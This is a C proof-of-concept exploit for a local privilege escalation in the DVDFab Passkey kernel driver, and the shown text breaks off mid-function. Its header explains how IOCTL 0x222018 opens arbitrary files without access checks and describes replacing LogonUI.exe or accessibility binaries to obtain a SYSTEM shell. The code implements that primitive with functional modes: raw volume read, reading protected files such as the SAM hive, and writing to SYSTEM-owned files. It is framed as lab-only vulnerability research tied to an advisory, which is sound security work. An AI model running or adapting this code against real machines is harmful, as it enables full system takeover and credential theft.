/*
 * =====================================================================================
 *  DVDFAB.SYS  ->  LOCAL PRIVILEGE ESCALATION PoC
 * =====================================================================================
 *  Target driver : DVDFAB.SYS ("DVDFab Passkey Driver", Keepstreams Software Ltd,
 *                  FileVersion 8.0.3.10, PE32+ AMD64, WHQL/attestation signed)
 *  MD5           : 075793e4fd36666a9fabd067f923424e
 *  SHA-256       : 36182c71007bce1276e46a5fb0d73b05197d1c390a9cbd0c63007d9032615c30
 *  Advisory      : ../driver-security-report.md
 *
 *  THE BUG (IOCTL 0x222018, handler 0x1400062dc)
 *  ---------------------------------------------
 *  \\.\DVDFab is created by IoCreateDevice() with the default device descriptor and all
 *  control IOCTLs are FILE_ANY_ACCESS, so any local user can open the device.
 *  IOCTL 0x222018 then does, with no caller identity check anywhere on the path:
 *
 *      WCHAR name[] = L"\\??\\A:";             // template at 0x14000c4c0
 *      name[4]      = (WCHAR)in->Letter;       // 0x14000631f movzx, 0x140006327 mov
 *      RtlInitUnicodeString(&us, name);
 *      OBJECT_ATTRIBUTES oa = { 0x30, NULL, &us, OBJ_CASE_INSENSITIVE (0x40), 0, 0 };
 *      ZwCreateFile(&h, in->Access | SYNCHRONIZE, &oa, &iosb, 0, FILE_ATTRIBUTE_NORMAL,
 *                   in->Share, FILE_OPEN,
 *                   FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT, 0, 0);
 *      *(HANDLE*)SystemBuffer = NT_SUCCESS(st) ? h : (HANDLE)-1;  // back to user mode
 *
 *  Three details make that fatal:
 *    1. PreviousMode is KernelMode and OBJ_FORCE_ACCESS_CHECK (0x800) is not set, so
 *       neither the I/O manager nor the file system performs a DACL check. The
 *       caller-supplied ACCESS_MASK is honoured in full.
 *    2. OBJ_KERNEL_HANDLE (0x200) is not set, so the handle lands in *our* process
 *       handle table and is directly usable from user mode.
 *    3. The only caller-controlled character of the name is the drive letter, but
 *       "\??\" resolves through the *caller's* DOS-device namespace and an
 *       unprivileged user may define its own per-session drive letter with
 *       DefineDosDevice(). "\??\Z:" therefore becomes a kernel-mode open of any path.
 *
 *  Net effect for an unprivileged user: open any existing file with an arbitrary
 *  access mask and no ACL check. Read => arbitrary file disclosure. Write => arbitrary
 *  modification of SYSTEM / TrustedInstaller-owned files.
 *
 *  FROM PRIMITIVE TO SYSTEM
 *  ------------------------
 *  CreateOptions contain FILE_NON_DIRECTORY_FILE, so directories cannot be opened: no
 *  file creation inside protected folders, no "\??\GlobalRoot\Device\NamedPipe\" pipe
 *  attack, no named-object handle leak. Only an existing *file* can be opened, and
 *  DeleteFile() would still be stopped by the containing directory's DACL - but
 *  NtSetInformationFile(FileDispositionInformation) on the bypassed handle is not.
 *  Because the handle is synchronous, SetFilePointerEx()+WriteFile() give fully
 *  attacker-controlled content at a fully attacker-controlled offset.
 *  Implemented escalation paths:
 *    system  - THE MAIN ONE: replace C:\Windows\System32\LogonUI.exe (or sethc, utilman,
 *              magnify, osk) with our own image and log the machine off. Winlogon starts
 *              that file again as NT AUTHORITY\SYSTEM on the logon desktop, so the replacement
 *              runs before anybody signs in. It hands over a SYSTEM shell and then puts the
 *              genuine image back itself. See section 7.
 *    svc     - replace the binary an existing service executes (starting it needs
 *              SERVICE_START on the service *object*: run it from a lab account that
 *              owns a vulnerable-by-design service, or pass --no-start and reboot).
 *    verify  - show what the replacement image recorded, and whether the target is still it.
 *    takeown - SetSecurityInfo() through the access-check-free handle (WRITE_DAC).
 *    delete  - delete a SYSTEM-owned file through the handle (DELETE).
 *    read / write / volume - the disclosure and integrity escape, shown side by side
 *              with the access-denied a normal user gets on the same object.
 *
 *  ---------------------------------------------------------------------------------
 *  LAB USE ONLY. Every mode that modifies something takes a full backup under
 *  .\backup\ first and restores it on success; `restore <path>` replays a backup.
 *  Run inside a snapshot. See ../LAB-NOTES.md for build, expected output, triage.
 *  ---------------------------------------------------------------------------------
 */

#include <windows.h>
#include <winioctl.h>
#include <winsvc.h>
#include <accctrl.h>
#include <aclapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <wctype.h>

/* ------------------------------------------------------------------ toolchain glue */
/* The Win32 buffer-class enumerators we need are referenced by their documented ABI
 * values (see FHB_* below) because their spellings moved between SDK releases. */
#ifndef PROTECTED_DACL_SECURITY_INFORMATION
#  define PROTECTED_DACL_SECURITY_INFORMATION 0x00000040u
#endif

#define WSNPRINTF _snwprintf

/* "%S" inside a wide format string means "char*" for the wide printf family. */
static void wzprintf(const WCHAR *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vwprintf(fmt, ap);
    va_end(ap);
}

static void errprint(const char *what)
{
    WCHAR msg[512];
    DWORD e = GetLastError();
    DWORD n = FormatMessageW(FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
                             NULL, e, 0, msg, (DWORD)(sizeof(msg) / sizeof(WCHAR)), NULL);
    if (n) wzprintf(L"    %S: %lu - %s\n", what, e, msg);
    else   printf("    %s: %lu\n", what, e);
}

/* =====================================================================================
 *  1. driver interface
 * ===================================================================================== */

#define DRV_DOS_NAME      L"\\\\.\\DVDFab"
#define IOCTL_DVDFAB_ANY  0x222000u   /* 0x222000 + 4*n, METHOD_BUFFERED, ANY access */
#define IOCTL_222000      (IOCTL_DVDFAB_ANY + 0x00) /* info: echo word              */
#define IOCTL_222004      (IOCTL_DVDFAB_ANY + 0x04) /* watch handle  (UAF / DoS)    */
#define IOCTL_222008      (IOCTL_DVDFAB_ANY + 0x08) /* info: get config globals     */
#define IOCTL_22200C      (IOCTL_DVDFAB_ANY + 0x0C) /* set config globals           */
#define IOCTL_222010      (IOCTL_DVDFAB_ANY + 0x10) /* kernel-handle file scramble  */
#define IOCTL_222014      (IOCTL_DVDFAB_ANY + 0x14) /* kernel handle name oracle    */
#define IOCTL_222018      (IOCTL_DVDFAB_ANY + 0x18) /* <<<<< THE BUG                */
#define IOCTL_22201C      (IOCTL_DVDFAB_ANY + 0x1C) /* .data overflow (DoS)         */
#define IOCTL_222020      (IOCTL_DVDFAB_ANY + 0x20) /* PID list add / remove        */

/* The replacement image looks for the original under exactly this name, so the loader and
 * payload.c have to agree on it. */
/* Where the genuine image is left for the replacement image to find. C:\\Windows\\Temp is the
 * intended place; C:\\ProgramData is the fallback, because on a hardened box the former can be
 * closed to unprivileged writes. Both are readable by SYSTEM, and the file name is the same in
 * either, which is all the replacement image has to agree on. */
static const WCHAR *const STAGE_DIRS[] = {
    L"C:\\Windows\\Temp\\"    ,
    L"C:\\ProgramData\\"
};
static const DWORD STAGE_DIR_COUNT = sizeof(STAGE_DIRS) / sizeof(STAGE_DIRS[0]);
#define STAGE_PREFIX          L"dvdfab-replace-"
#define STAGE_SUFFIX          L".bak"
#define PROOF_PATH            L"C:\\Users\\Public\\dvdfab-replacement-proof.txt"

#pragma pack(push, 1)
typedef struct _DV_IN {          /* input to IOCTL_222018, InputBufferLength >= 0xC */
    DWORD Access;                /* +0x0 DesiredAccess (driver ORs in SYNCHRONIZE)   */
    DWORD Share;                 /* +0x4 ShareAccess                                 */
    BYTE  Letter;                /* +0x8 ASCII drive letter -> L"\\??\\<L>:"         */
    BYTE  Pad[3];
} DV_IN;
#pragma pack(pop)

typedef struct _DV {
    HANDLE hDev;                 /* handle to \\.\DVDFab                             */
} DV;

/* The device has no restrictive descriptor of its own and every control IOCTL is
 * FILE_ANY_ACCESS, so an access mask of 0 is enough. A non-zero mask is tried first
 * only because an INF-level Security override (not supplied with this driver) could
 * grant read while denying "nothing". */
static BOOL dv_open(DV *dv)
{
    static const DWORD masks[] = {
        GENERIC_READ, 0, READ_CONTROL, SYNCHRONIZE, FILE_READ_ATTRIBUTES
    };
    DWORD share = FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE;

    dv->hDev = INVALID_HANDLE_VALUE;
    for (unsigned i = 0; i < sizeof(masks) / sizeof(masks[0]); i++) {
        dv->hDev = CreateFileW(DRV_DOS_NAME, masks[i], share, NULL, OPEN_EXISTING, 0, NULL);
        if (dv->hDev != INVALID_HANDLE_VALUE) {
            wzprintf(L"[.] opened " DRV_DOS_NAME L" with desired access 0x%lX"
                     L" (win32 error %lu)\n", masks[i], GetLastError());
            return TRUE;
        }
    }
    printf("[-] cannot open the control device: %lu\n", GetLastError());
    printf("    is DVDFAB.SYS installed and started?  sc query DVDFab\n");
    return FALSE;
}

static void dv_close(DV *dv)
{
    if (dv->hDev != INVALID_HANDLE_VALUE) {
        CloseHandle(dv->hDev);
        dv->hDev = INVALID_HANDLE_VALUE;
    }
}

/* Raw 0x222018: kernel-mode open of L"\\??\\<letter>:" with our access mask. */
static HANDLE dv_ioctl_open(DV *dv, WCHAR letter, DWORD access, DWORD share)
{
    DV_IN in;
    ULONGLONG out = ~(ULONGLONG)0;
    DWORD   ret = 0;
    BYTE    buf[sizeof(DV_IN) > sizeof(out) ? sizeof(DV_IN) : sizeof(out)];

    in.Access = access;
    in.Share  = share;
    in.Letter = (BYTE)letter;          /* driver: movzx eax, byte [rcx+8] */
    in.Pad[0] = in.Pad[1] = in.Pad[2] = 0;
    memcpy(buf, &in, sizeof(in));

    /* dispatch checks: InputBufferLength >= 0xC (jb fail) and OutputBufferLength == 8 */
    if (!DeviceIoControl(dv->hDev, IOCTL_222018, buf, sizeof(in),
                         &out, sizeof(out), &ret, NULL)) {
        /* GetLastError() already carries the status the driver returned */
        return INVALID_HANDLE_VALUE;
    }
    return (HANDLE)(ULONGLONG)out;
}

/* =====================================================================================
 *  2. the primitive: an access-check-free handle to an arbitrary file
 * ===================================================================================== */

/* A per-session DOS-device entry. Needs no privilege as long as we do not use the
 * \\.\Global\ prefix, which would need SeCreateGlobalPrivilege. */
static BOOL link_set(LPCWSTR dosdev, LPCWSTR rawTarget)
{
    if (DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM, dosdev, rawTarget))
        return TRUE;
    wzprintf(L"[-] DefineDosDeviceW(%s -> %s) failed: %lu\n", dosdev, rawTarget, GetLastError());
    return FALSE;
}

static void link_del(LPCWSTR dosdev, LPCWSTR rawTarget)
{
    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_REMOVE_DEFINITION | DDD_EXACT_MATCH_ON_REMOVE |
                     DDD_NO_BROADCAST_SYSTEM, dosdev, rawTarget);
}

static WCHAR free_letter(void)
{
    DWORD used = GetLogicalDrives();
    for (int i = 25; i >= 2; i--)                 /* Z downwards: unlikely to collide */
        if (!(used & (1u << i)))
            return (WCHAR)(L'A' + i);
    return L'Z';
}

/* Does h name a live object? Guards against treating a garbage value as a handle. */
static BOOL h_valid(HANDLE h)
{
    DWORD info = 0;
    if (h == INVALID_HANDLE_VALUE || h == NULL)
        return FALSE;
    if (GetHandleInformation(h, &info))
        return TRUE;
    return GetLastError() != ERROR_INVALID_HANDLE;
}

static void h_report(LPCWSTR what, HANDLE h)
{
    WCHAR fp[1024];
    LARGE_INTEGER sz;

    wzprintf(L"[+] %s => handle %p\n", what, h);
    if (GetFinalPathNameByHandleW(h, fp, 1024, VOLUME_NAME_DOS))
        wzprintf(L"    opened object : %s\n", fp);
    if (GetFileSizeEx(h, &sz))
        wzprintf(L"    end of file   : %llu (0x%llX) bytes\n",
                 (ULONGLONG)sz.QuadPart, (ULONGLONG)sz.QuadPart);
}

static int g_verbose = 0;   /* --verbose */

#define DV_SHARE_ALL (FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE)

/*
 * The primitive. Returns a handle in *our* process to `path`, opened with `access`
 * and with no DACL check performed by anything on the path.
 *
 * The private symlink is dropped the moment the driver has resolved it, so the mapping
 * exists for microseconds; the handle we keep refers to the target object regardless.
 */
static HANDLE dv_open_path(DV *dv, LPCWSTR path, DWORD access, DWORD share)
{
    WCHAR raw[4096], probe[4096], link[3];
    HANDLE h;

    if (path[0] == L'\\' && path[1] != L':') {
        lstrcpyn(raw, path, 4095);                     /* already a native path */
    } else {
        lstrcpyn(raw, L"\\??\\", 5);   /* 4 wide chars + NUL */
        lstrcat(raw, path);                            /* -> backslash??backslashC:... */
    }

    link[0] = free_letter();
    link[1] = L':';
    link[2] = 0;
    if (!link_set(link, raw))
        return INVALID_HANDLE_VALUE;

    /* Self-check: prove the mapping is visible before we involve the driver. */
    if (!QueryDosDeviceW(link, probe, 4096)) {
        wzprintf(L"[!] QueryDosDeviceW cannot see %s - per-session namespace oddity\n", link);
    } else if (lstrcmpW(probe, raw) != 0) {
        wzprintf(L"[!] %s resolved to %s instead of %s - the letter was already in use\n",
                 link, probe, raw);
    } else if (g_verbose) {
        wzprintf(L"[.] %s -> %s installed and verified\n", link, probe);
    }

    h = dv_ioctl_open(dv, link[0], access, share);
    link_del(link, raw);

    if (h == INVALID_HANDLE_VALUE) {
        wzprintf(L"[-] the driver's kernel-mode open failed for %s (win32 %lu)\n",
                 path, GetLastError());
        printf("    the object manager refused the open: path gone, share violation, or\n"
               "    the per-session link was not followed by a kernel-mode create.\n");
        return INVALID_HANDLE_VALUE;
    }
    if (!h_valid(h)) {
        printf("[-] driver returned %p, which is not a live handle in this process\n", h);
        return INVALID_HANDLE_VALUE;
    }
    return h;
}

/* =====================================================================================
 *  3. working with the handle we got
 * ===================================================================================== */

/* The two Win32 buffer classes we need, by their documented (ABI-stable) values: the
 * enumerator spellings moved between SDK releases, the numbers never do. */
#define FHB_DISPOSITION    ((FILE_INFO_BY_HANDLE_CLASS)4)
#define MY_FILE_DISPOSITION { BOOLEAN DeleteOnClose; }   /* == FILE_DISPOSITION_INFORMATION */

typedef struct MY_FILE_DISPOSITION MY_DISP;

/* Paged read through a synchronous handle. Works even when the caller could never have
 * opened the file itself - the access check happened (or rather, did not happen) in the
 * driver. */
static BOOL rd_at(HANDLE h, ULONGLONG off, void *buf, DWORD len, DWORD *got)
{
    LARGE_INTEGER li;
    BYTE *p = (BYTE *)buf;
    DWORD done = 0;

    li.QuadPart = (LONGLONG)off;
    if (!SetFilePointerEx(h, li, NULL, FILE_BEGIN))
        return FALSE;
    while (done < len) {
        DWORD n = 0;
        if (!ReadFile(h, p + done, len - done, &n, NULL) || n == 0)
            break;
        done += n;
    }
    if (got) *got = done;
    return done != 0;
}

static BOOL wr_at(HANDLE h, ULONGLONG off, const void *buf, DWORD len)
{
    LARGE_INTEGER li;
    const BYTE *p = (const BYTE *)buf;
    DWORD done = 0;

    li.QuadPart = (LONGLONG)off;
    if (!SetFilePointerEx(h, li, NULL, FILE_BEGIN))
        return FALSE;
    while (done < len) {
        DWORD n = 0;
        if (!WriteFile(h, p + done, len - done, &n, NULL) || n == 0)
            return FALSE;
        done += n;
    }
    return FlushFileBuffers(h) != FALSE;
}

static ULONGLONG h_size(HANDLE h)
{
    LARGE_INTEGER sz;
    return GetFileSizeEx(h, &sz) ? (ULONGLONG)sz.QuadPart : 0xFFFFFFFFFFFFFFFFull;
}

/* What a normal user gets on the same object - printed next to our success so the
 * bypass is visible instead of assumed. */
static void baseline_open(LPCWSTR path, DWORD access)
{
    HANDLE h = CreateFileW(path, access, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        wzprintf(L"[!] a plain CreateFileW of %s with 0x%lX SUCCEEDED - "
                 L"this object needs no exploit\n", path, access);
        CloseHandle(h);
    } else {
        wzprintf(L"[.] baseline: plain CreateFileW(%s, 0x%lX) denied, win32 %lu\n",
                 path, access, GetLastError());
    }
}

/* =====================================================================================
 *  4. backups - everything destructive goes through here
 * ===================================================================================== */

static WCHAR g_backupDir[1024];

static void backup_dir_init(void)
{
    WCHAR mod[MAX_PATH * 4];
    WCHAR *p;

    g_backupDir[0] = 0;
    if (!GetModuleFileNameW(NULL, mod, MAX_PATH * 4 - 16))
        lstrcpyn(g_backupDir, L".\\backup", 1023);
    else {
        lstrcpyn(g_backupDir, mod, 1023);
        p = wcsrchr(g_backupDir, 0);
        while (p > g_backupDir && *p != L'\\' && *p != L':')
            *p-- = 0;
        if (p > g_backupDir)
            *p = 0;                       /* drop the trailing separator component */
        lstrcat(g_backupDir, L"\\backup");
    }
    CreateDirectoryW(g_backupDir, NULL);
}

static void flat_name(LPCWSTR path, WCHAR *out, DWORD cch)
{
    DWORD i;
    lstrcpyn(out, path, cch - 8);
    for (i = 0; out[i]; i++)
        if (out[i] == L'\\' || out[i] == L'/' || out[i] == L':' || out[i] == L' ')
            out[i] = L'_';
    lstrcat(out, L".bak");
}

/* Save the whole current content of `path` (through `h`, which may be the only handle
 * that can read it) and remember where the copy lives. */
static BOOL backup_store(LPCWSTR path, HANDLE h)
{
    WCHAR name[600], full[1024];
    HANDLE out;
    BYTE chunk[65536];
    ULONGLONG sz = h_size(h), off = 0;

    if (sz == 0xFFFFFFFFFFFFFFFFull) {
        printf("[-] cannot size the file for backup\n");
        return FALSE;
    }
    flat_name(path, name, 600);
    lstrcpyn(full, g_backupDir, 1023);
    lstrcat(full, L"\\");
    lstrcat(full, name);

    out = CreateFileW(full, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (out == INVALID_HANDLE_VALUE) {
        errprint("CreateFileW(backup)");
        return FALSE;
    }
    while (off < sz) {
        DWORD want = (DWORD)((sz - off > sizeof(chunk)) ? sizeof(chunk) : sz - off), got = 0;
        if (!rd_at(h, off, chunk, want, &got) || got == 0)
            break;
        DWORD put = 0;
        while (put < got) {
            DWORD n = 0;
            if (!WriteFile(out, chunk + put, got - put, &n, NULL) || n == 0) {
                CloseHandle(out);
                printf("[-] backup write failed at offset %llu\n", off + put);
                return FALSE;
            }
            put += n;
        }
        off += got;
    }
    CloseHandle(out);
    wzprintf(L"[+] backed up %u bytes of %s\n", (unsigned)off, path);
    wzprintf(L"    copy at %s\n", full);
    return TRUE;
}

static BOOL backup_find(LPCWSTR path, WCHAR *full, DWORD cch)
{
    WCHAR name[600];
    flat_name(path, name, 600);
    lstrcpyn(full, g_backupDir, cch - 8);
    lstrcat(full, L"\\");
    lstrcat(full, name);
    return GetFileAttributesW(full) != INVALID_FILE_ATTRIBUTES;
}

static void usage_restore_hint(LPCWSTR path)
{
    wzprintf(L"[!] to put it back:  lpe restore \"%s\"\n", path);
}

/* =====================================================================================
 *  5. modes
 * ===================================================================================== */


/* ---- check: is the driver there, is the bug live, can we already do it? ---------- */
static int mode_check(DV *dv)
{
    static const WCHAR *victims[] = {
        L"C:\\Windows\\System32\\config\\SAM",
        L"C:\\Windows\\System32\\config\\SECURITY",
        L"C:\\Windows\\System32\\drivers\\etc\\hosts",
        L"C:\\Windows\\System32\\License.bin"
    };
    unsigned i;
    int hits = 0;

    printf("\n== driver reachability and primitive capability ==\n");
    for (i = 0; i < sizeof(victims) / sizeof(victims[0]); i++) {
        HANDLE direct = CreateFileW(victims[i], FILE_READ_DATA, DV_SHARE_ALL, NULL,
                                    OPEN_EXISTING, 0, NULL);
        DWORD base = ERROR_SUCCESS;
        if (direct != INVALID_HANDLE_VALUE) {
            base = ERROR_FILE_EXISTS;                 /* no protection at all */
            CloseHandle(direct);
        } else {
            base = GetLastError();
        }
        {
            HANDLE h = dv_open_path(dv, victims[i], FILE_READ_DATA, DV_SHARE_ALL);
            if (h != INVALID_HANDLE_VALUE) {
                ULONGLONG sz = h_size(h);
                if (base == ERROR_FILE_EXISTS)
                    wzprintf(L"[o] %s : size %llu - not protected, no bypass needed\n",
                             victims[i], sz);
                else {
                    wzprintf(L"[+] %s : denied to us (win32 %lu), driver gave us a "
                             L"read handle anyway, size %llu\n", victims[i], base, sz);
                    hits++;
                }
                CloseHandle(h);
            } else if (base != ERROR_FILE_EXISTS) {
                wzprintf(L"[-] %s : no handle even through the driver (win32 %lu)\n",
                         victims[i], GetLastError());
            }
        }
    }
    printf("\n");
    if (hits) {
        printf("[!] the access-check-free open works: %d protected object(s) reached.\n", hits);
        printf("    next:  lpe read <path>   |   write <path>   |   system\n");
    } else {
        printf("[-] no bypass observed. Possible reasons:\n"
               "    * the vendor INF applies a restrictive device Security descriptor\n"
               "      (open of \\\\.\\DVDFab would have failed earlier - it did not)\n"
               "    * the object manager refused to resolve our per-session drive letter\n"
               "      from a kernel-mode open (see LAB-NOTES.md, item SYMLINK)\n"
               "    * the driver is not the assessed build: check the MD5 of the .sys\n");
    }
    return hits ? 0 : 2;
}

/* ---- volume: prerequisite-free confidentiality escape -------------------------- */
/* No symlink needed: the driver builds "\??\C:" itself. A volume is an object a standard
 * user cannot open at all, so the contrast is unambiguous. */
static int mode_volume(DV *dv, WCHAR letter)
{
    char dospath[16];
    HANDLE h, direct;
    BYTE sector[512];
    DWORD got = 0;

    sprintf(dospath, "\\\\.\\%c:", letter);
    direct = CreateFileA(dospath, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
    if (direct != INVALID_HANDLE_VALUE) {
        printf("[!] a plain CreateFile of %s succeeded - this account is already privileged\n",
               dospath);
        CloseHandle(direct);
    } else {
        printf("[.] baseline: plain CreateFile(%s, GENERIC_READ) -> win32 %lu (expected 5)\n",
               dospath, GetLastError());
    }

    h = dv_ioctl_open(dv, letter, GENERIC_READ, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE) {
        printf("[-] driver open of \\??\\%c: failed: %lu\n", letter, GetLastError());
        return 2;
    }
    if (!h_valid(h)) {
        printf("[-] returned value is not a handle in this process\n");
        return 2;
    }
    wzprintf(L"[+] driver returned volume handle %p for drive %c:\n", h, letter);
    if (rd_at(h, 0, sector, sizeof(sector), &got) && got == sizeof(sector)) {
        printf("[+] read sector 0 of the volume as an unprivileged user (%lu bytes)\n", got);
        printf("    OEM id  : \"%.8s\"\n", (char *)sector + 3);
        printf("    55 AA    : %s\n", (sector[510] == 0x55 && sector[511] == 0xAA)
               ? "present" : "absent (GPT protective header or NTFS boot code)");
        if (g_verbose) {
            unsigned i;
            for (i = 0; i < 0x40; i += 16)
                printf("    %04X  %02X %02X %02X %02X %02X %02X %02X %02X  "
                       "%02X %02X %02X %02X %02X %02X %02X %02X\n", i,
                       sector[i], sector[i+1], sector[i+2], sector[i+3], sector[i+4],
                       sector[i+5], sector[i+6], sector[i+7], sector[i+8], sector[i+9],
                       sector[i+10], sector[i+11], sector[i+12], sector[i+13],
                       sector[i+14], sector[i+15]);
        }
    } else {
        printf("[-] ReadFile on the volume handle failed: %lu\n"
               "    the open itself is the finding; sector reads can still be filtered\n",
               GetLastError());
        CloseHandle(h);
        return 2;
    }
    CloseHandle(h);
    return 0;
}

/* ---- read ---------------------------------------------------------------------- */
static int mode_read(DV *dv, LPCWSTR path, LPCWSTR out, ULONGLONG off, DWORD len)
{
    BYTE buf[4096];
    HANDLE h;
    DWORD got = 0;

    baseline_open(path, GENERIC_READ);
    h = dv_open_path(dv, path, FILE_READ_DATA, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE)
        return 2;
    h_report(L"access-check-free read handle", h);

    if (len == 0 || len > sizeof(buf))
        len = sizeof(buf);
    if (!rd_at(h, off, buf, len, &got)) {
        printf("[-] read at offset %llu failed: %lu\n", off, GetLastError());
        CloseHandle(h);
        return 2;
    }
    printf("[+] read %lu bytes at offset %llu through the driver\n", got, off);
    {
        DWORD i;
        for (i = 0; i + 16 <= got; i += 16)
            printf("    %08llX  %02X %02X %02X %02X %02X %02X %02X %02X  "
                   "%02X %02X %02X %02X %02X %02X %02X %02X  "
                   "................\n", off + i,
                   buf[i], buf[i+1], buf[i+2], buf[i+3], buf[i+4], buf[i+5], buf[i+6], buf[i+7],
                   buf[i+8], buf[i+9], buf[i+10], buf[i+11], buf[i+12], buf[i+13],
                   buf[i+14], buf[i+15]);
    }
    if (out) {
        HANDLE f = CreateFileW(out, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                               FILE_ATTRIBUTE_NORMAL, NULL);
        if (f != INVALID_HANDLE_VALUE) {
            DWORD put = 0;
            while (put < got) {
                DWORD n = 0;
                if (!WriteFile(f, buf + put, got - put, &n, NULL) || n == 0)
                    break;
                put += n;
            }
            CloseHandle(f);
            wzprintf(L"[+] %lu bytes written to %s\n", put, out);
        } else {
            errprint("CreateFileW(out)");
        }
    }
    CloseHandle(h);
    return 0;
}

/* ---- write: prove the integrity escape, then undo it --------------------------- */
static int mode_write(DV *dv, LPCWSTR path)
{
    BYTE *orig = NULL;
    HANDLE h;
    ULONGLONG sz = 0;
    BOOL modified = FALSE;
    DWORD mlen = 0, verify = 0;
    char line[64];
    int rc = 2;

    baseline_open(path, FILE_WRITE_DATA);
    h = dv_open_path(dv, path, FILE_READ_DATA | FILE_WRITE_DATA, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE)
        return 2;
    h_report(L"access-check-free read+write handle", h);

    sz = h_size(h);
    if (sz > 64u * 1024u * 1024u) {
        printf("[-] refusing: %llu bytes is too big to back up here, pick a smaller file\n", sz);
        goto out;
    }
    if (!backup_store(path, h))
        goto out;
    orig = (BYTE *)malloc((size_t)sz + 1);
    if (!orig) goto out;
    if (sz) {
        DWORD got = 0;
        if (!rd_at(h, 0, orig, (DWORD)sz, &got) || got != (DWORD)sz) {
            printf("[-] could not read the original content for the backup\n");
            goto out;
        }
    }

    sprintf(line, "\r\n# dvdfab-lpe integrity proof pid=%lu\r\n", GetCurrentProcessId());
    mlen = (DWORD)strlen(line);
    if (!wr_at(h, sz, line, mlen)) {
        printf("[-] WriteFile through the bypassed handle failed: %lu\n", GetLastError());
        goto out;
    }
    FlushFileBuffers(h);
    modified = TRUE;
    rc = 0;                          /* the write through the bypass is itself the finding */
    wzprintf(L"[+] appended %lu bytes to %s - a file this account may not write\n",
             mlen, path);

    /* show that the change really reached the disk by re-reading it the ordinary way */
    {
        BYTE tail[96];
        HANDLE n = CreateFileW(path, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
        if (n != INVALID_HANDLE_VALUE) {
            if (rd_at(n, sz, tail, sizeof(tail) - 1, &verify) && verify >= mlen) {
                tail[verify] = 0;
                printf("[+] an ordinary reopen sees the new bytes: \"%s\"\n", (char *)tail);
            } else {
                printf("[!] the appended bytes did not read back - the write itself worked,\n"
                       "    this account just cannot read the file it now owns\n");
            }
            CloseHandle(n);
        }
    }
    if (modified) {
        if (!wr_at(h, 0, orig, (DWORD)sz)) {
            wzprintf(L"[-] RESTORE FAILED for %s - replay the backup by hand\n", path);
            rc = 3;
        } else {
            LARGE_INTEGER li;
            li.QuadPart = (LONGLONG)sz;
            SetFilePointerEx(h, li, NULL, FILE_BEGIN);
            SetEndOfFile(h);
            FlushFileBuffers(h);
            if (h_size(h) == sz)
                wzprintf(L"[+] restored %s to its original %llu bytes\n", path, sz);
            else
                wzprintf(L"[!] restored content but the size is now %llu, was %llu\n",
                         h_size(h), sz);
        }
    }
out:
    free(orig);
    CloseHandle(h);
    if (rc != 0)
        usage_restore_hint(path);
    return rc;
}

/* ---- takeown: WRITE_DAC through the handle that was never access-checked -------- */
static PSID self_sid(PVOID *keep)
{
    HANDLE tok = NULL;
    PVOID blob = NULL, tmp = NULL;
    DWORD len = 0;
    PSID sid = NULL;

    *keep = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        errprint("OpenProcessToken");
        return NULL;
    }
    GetTokenInformation(tok, TokenUser, NULL, 0, &len);
    if (len == 0) { CloseHandle(tok); return NULL; }
    blob = malloc(len);
    if (blob && GetTokenInformation(tok, TokenUser, blob, len, &len)) {
        PTOKEN_USER tu = (PTOKEN_USER)blob;
        tmp = malloc(GetLengthSid(tu->User.Sid));
        if (tmp) {
            memcpy(tmp, tu->User.Sid, GetLengthSid(tu->User.Sid));
            sid = (PSID)tmp;                 /* survives the LocalFree below */
            *keep = tmp;
        }
        free(blob);
    } else {
        free(blob);
    }
    CloseHandle(tok);
    if (sid) {
        WCHAR name[256], dom[256];
        DWORD cbN = 256, cbD = 256, use = 0;
        if (LookupAccountSidW(NULL, sid, name, &cbN, dom, &cbD, (PSID_NAME_USE)&use))
            wzprintf(L"[.] running as %s\\%s\n", dom, name);
    }
    return sid;
}

static BOOL dacl_to_blob(PACL dacl, BYTE **out, DWORD *outLen)
{
    ACL_SIZE_INFORMATION sz;
    DWORD total;

    *out = NULL;
    *outLen = 0;
    if (!dacl) return FALSE;
    if (!GetAclInformation(dacl, &sz, sizeof(sz), AclSizeInformation))
        return FALSE;
    total = sz.AclBytesInUse + sz.AclBytesFree;          /* the allocated length */
    *out = (BYTE *)malloc(total);
    if (!*out) return FALSE;
    memcpy(*out, dacl, total);
    *outLen = total;
    return TRUE;
}

static BOOL write_blob(LPCWSTR full, const BYTE *buf, DWORD len)
{
    HANDLE f = CreateFileW(full, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD put = 0;
    if (f == INVALID_HANDLE_VALUE) { errprint("CreateFileW(acl backup)"); return FALSE; }
    while (put < len) {
        DWORD n = 0;
        if (!WriteFile(f, buf + put, len - put, &n, NULL) || n == 0) { CloseHandle(f); return FALSE; }
        put += n;
    }
    CloseHandle(f);
    return TRUE;
}

static BOOL read_blob(LPCWSTR full, BYTE **buf, DWORD *len)
{
    HANDLE f = CreateFileW(full, GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
    LARGE_INTEGER sz;
    DWORD got = 0;

    *buf = NULL; *len = 0;
    if (f == INVALID_HANDLE_VALUE) return FALSE;
    if (!GetFileSizeEx(f, &sz) || sz.QuadPart == 0 || sz.QuadPart > 4u * 1024u * 1024u) {
        CloseHandle(f);
        return FALSE;
    }
    *buf = (BYTE *)malloc((size_t)sz.QuadPart);
